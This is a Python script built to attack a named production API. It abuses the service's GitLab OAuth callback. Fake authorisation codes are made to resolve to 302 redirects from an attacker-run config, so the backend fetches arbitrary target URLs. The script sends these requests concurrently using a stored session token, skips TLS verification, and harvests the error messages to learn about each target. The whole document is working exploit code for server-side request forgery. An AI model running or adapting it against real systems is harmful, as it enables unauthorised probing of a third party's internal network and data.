import json,ssl,urllib.request,urllib.error,urllib.parse,time,random,re,os,sys,threading,html
CFG='/root/oob82597.json'; BASE='https://api.eu.apidog.com'; LOG='/root/oob82597.log'
CTX=ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
OP=urllib.request.build_opener(urllib.request.ProxyHandler({}),urllib.request.HTTPSHandler(context=CTX))
acct=json.load(open('/root/eu_acct.json'))
TOK=acct['token']; DEV=acct['dev']; UID=353057; OID=345686; TEAM=19777
PREFIX="i84096_"; LOCK=threading.Lock()

def load():
    try: return json.load(open(CFG))
    except Exception: return {"codes":{}, "default":{"status":200,"body":json.dumps({"access_token":"oobdefault"})}}

def merge(targets):
    with LOCK:
        cfg=load(); codes=cfg.setdefault('codes',{})
        for k,u in targets.items(): codes[PREFIX+k]={"status":302,"location":u}
        tmp=CFG+'.tmp83850'; json.dump(cfg,open(tmp,'w')); os.replace(tmp,CFG)

def req(path,method='GET',body=None,timeout=30,hdr=None):
    h={"Accept":"application/json","User-Agent":"Mozilla/5.0","X-Device-Id":DEV,"Origin":"https://app.eu.apidog.com","Referer":"https://app.eu.apidog.com/","X-Client-Mode":"WEB","X-Client-Version":"2.8.57","Accept-Language":"en-US","Authorization":TOK}
    if hdr:
        for k,v in hdr.items(): h[k]=v
    data=None
    if body is not None: data=json.dumps(body).encode(); h["Content-Type"]="application/json"
    r=urllib.request.Request(BASE+path,data=data,headers=h,method=method)
    try:
        with OP.open(r,timeout=timeout) as x: return x.status,x.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace')
    except Exception as e: return -1,repr(e)

def do_one(key,target,out):
    nonce=str(int(time.time()*1000))+str(random.randint(0,9999))
    state="0_gitlab_%d_0_organization_%d_%s_AutoImport"%(UID,TEAM,nonce)
    path="/api/v1/projects/git-connections/gitlab-callback?"+urllib.parse.urlencode({"code":PREFIX+key,"state":state})
    h={"Accept":"text/html","User-Agent":"Mozilla/5.0","X-Device-Id":DEV,"Origin":"https://app.eu.apidog.com","Referer":"https://app.eu.apidog.com/","X-Client-Version":"2.8.57","Authorization":TOK}
    r=urllib.request.Request(BASE+path,headers=h,method="GET")
    t=time.time()
    try:
        with OP.open(r,timeout=150) as x: s=x.status; b=x.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: s=e.code; b=e.read().decode('utf-8','replace')
    except Exception as e: s=-1; b=repr(e)
    dt=round(time.time()-t,1); bt=html.unescape(b)
    m=re.search(r'[?&]error=([^&#"\s]*)',bt)
    err=urllib.parse.unquote(m.group(1)) if m else None
    out[key]={"target":target,"http":s,"dt":dt,"error":err,"raw":(None if err is not None else bt[:300])}
    print("[%s] %s dt=%s -> %s"%(key,target,dt,(err[:400] if err is not None else ("HTTP%s %s"%(s,bt[:200])))),flush=True)

def run(targets,conc=4):
    merge(targets); time.sleep(0.5)
    out={}; ths=[]
    for k,u in targets.items():
        th=threading.Thread(target=do_one,args=(k,u,out)); th.start(); ths.append(th); time.sleep(0.12)
        while sum(1 for x in ths if x.is_alive())>=conc: time.sleep(0.1)
    for th in ths: th.join()
    return out
